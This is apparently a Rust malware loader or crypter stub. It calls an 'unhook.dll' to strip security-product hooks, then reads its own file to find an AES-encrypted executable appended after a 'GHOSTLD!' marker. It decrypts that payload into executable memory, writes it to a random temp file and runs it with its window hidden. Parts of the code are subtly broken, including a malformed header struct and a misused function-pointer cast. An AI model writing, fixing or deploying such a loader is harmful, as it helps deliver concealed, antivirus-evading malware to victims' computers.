#![windows_subsystem = "windows"]

use std::os::windows::process::CommandExt;
use std::process::Command;
use std::ffi::c_void;
use std::ptr;
use std::mem;
use aes::Aes256;
use cbc::Decryptor;
use cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::fs;
use rand::Rng;

#[repr(C)]
struct IMAGE_DOS_HEADER {
    e_magic: u16,
    e_lfarlc: u16,
    e_cblp: u16,
    e_cp: u16,
    e_crlc: u16,
    e_cparhdr: u16,
    e_minalloc: u16,
    e_maxalloc: u16,
    e_ss: u16,
    e_sp: u16,
    e_csum: u16,
    e_ip: u16,
    e_cs: u16,
    e_lfarlc2: u16,
    e_ovno: u16,
    e_res: [u16; 4],
    e_oemid: u16,
    e_oeminfo: u16,
    e_res2: [u16; 10],
    e_lfanew: i32,
}

const MAGIC: &[u8; 8] = b"GHOSTLD!";

fn find_last(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).rposition(|w| w == needle)
}

fn hex_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 2);
    let mut i = 0;
    while i + 1 < s.len() {
        let hi = (s[i] as char).to_digit(16)?;
        let lo = (s[i + 1] as char).to_digit(16)?;
        out.push((hi * 16 + lo) as u8);
        i += 2;
    }
    Some(out)
}

// Windows API declarations
extern "system" {
    fn LoadLibraryA(lpszlib: *const i8) -> *mut c_void;
    fn GetProcAddress(hmod: *mut c_void, lpszproc: *const i8) -> *mut c_void;
    fn FreeLibrary(hmod: *mut c_void) -> BOOL;
    fn VirtualAlloc(
        lpaddress: *mut c_void,
        dssize: usize,
        flallocationtype: u32,
        flprotect: u32,
    ) -> *mut c_void;
}

const MEM_COMMIT: u32 = 0x1000;
const PAGE_EXECUTE_READWRITE: u32 = 0x40;
const TRUE: BOOL = 1;
type BOOL = i32;

#[cfg(windows)]
fn main() {
    // 1. Load our unhooking DLL (from same directory)
    let mut exe_path = String::from(std::env::current_exe().unwrap().to_string_lossy());
    exe_path.truncate(exe_path.rfind('\\').unwrap_or(exe_path.len()));
    exe_path.push_str("\\unhook.dll");

    unsafe {
        let dll_path = exe_path.as_ptr() as *const i8;
        let hmod = LoadLibraryA(dll_path);
        if hmod.is_null() { return; }

        // Get InitializeUnhooks function
        let init_func = mem::transmute::<*mut c_void, *const fn()>(&*(*(vec![
            GetProcAddress(hmod, b"InitializeUnhooks\0".as_ptr() as *const i8)
        ][0])));

        if !init_func.is_null() {
            // Call unhook function
            (init_func)();
        }

        // Optional: cleanup later
        // FreeLibrary(hmod);
    }

    // 2. Read Self
    let exe_path = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };
    let data = match fs::read(&exe_path) {
        Ok(d) => d,
        Err(_) => return,
    };

    // 3. Find Payload
    let pos = match find_last(&data, MAGIC) {
        Some(p) => p + MAGIC.len(),
        None => return,
    };

    if pos + 80 > data.len() { return; }

    let key_hex = &data[pos..pos + 64];
    let iv = &data[pos + 64..pos + 80];
    let ciphertext = &data[pos + 80..];

    // 4. Decrypt Payload
    let key = match hex_decode(key_hex) {
        Some(k) if k.len() == 32 => k,
        _ => return,
    };

    let decryptor = match Decryptor::<Aes256>::new_from_slices(&key, iv) {
        Ok(d) => d,
        Err(_) => return,
    };

    let mut buf = vec![0u8; ciphertext.len()];
    let plaintext = match decryptor.decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut buf) {
        Ok(p) => {
            // Anti-Tamper: Check MZ
            if p.len() >= 2 && &p[0..2] != b"MZ" { return; }
            p.to_vec()
        },
        Err(_) => return,
    };

    // 5. In-Memory Execution (Optional: keep temp file as fallback)
    let payload_len = plaintext.len();
    let addr = unsafe {
        VirtualAlloc(
            ptr::null_mut(),
            payload_len,
            MEM_COMMIT,
            PAGE_EXECUTE_READWRITE,
        )
    };

    if addr.is_null() { return; }

    // Copy payload
    unsafe {
        ptr::copy_nonoverlapping(
            plaintext.as_ptr(),
            addr as *mut u8,
            payload_len,
        );
    }

    // 6. Run (either via entry point or spawn child)
    // For simplicity, we write to temp and run
    let temp_name = format!(
        "~{}.exe",
        rand::thread_rng().gen::<u64>()
    );
    let temp_path = std::env::temp_dir().join(temp_name);

    fs::write(&temp_path, &plaintext).ok();

    // Spawn Hidden
    if let Ok(mut child) = Command::new(&temp_path)
        .creation_flags(0x08000000) // CREATE_NO_WINDOW
        .spawn()
    {
        let _ = child.wait();
        fs::remove_file(&temp_path).ok();
    }
}
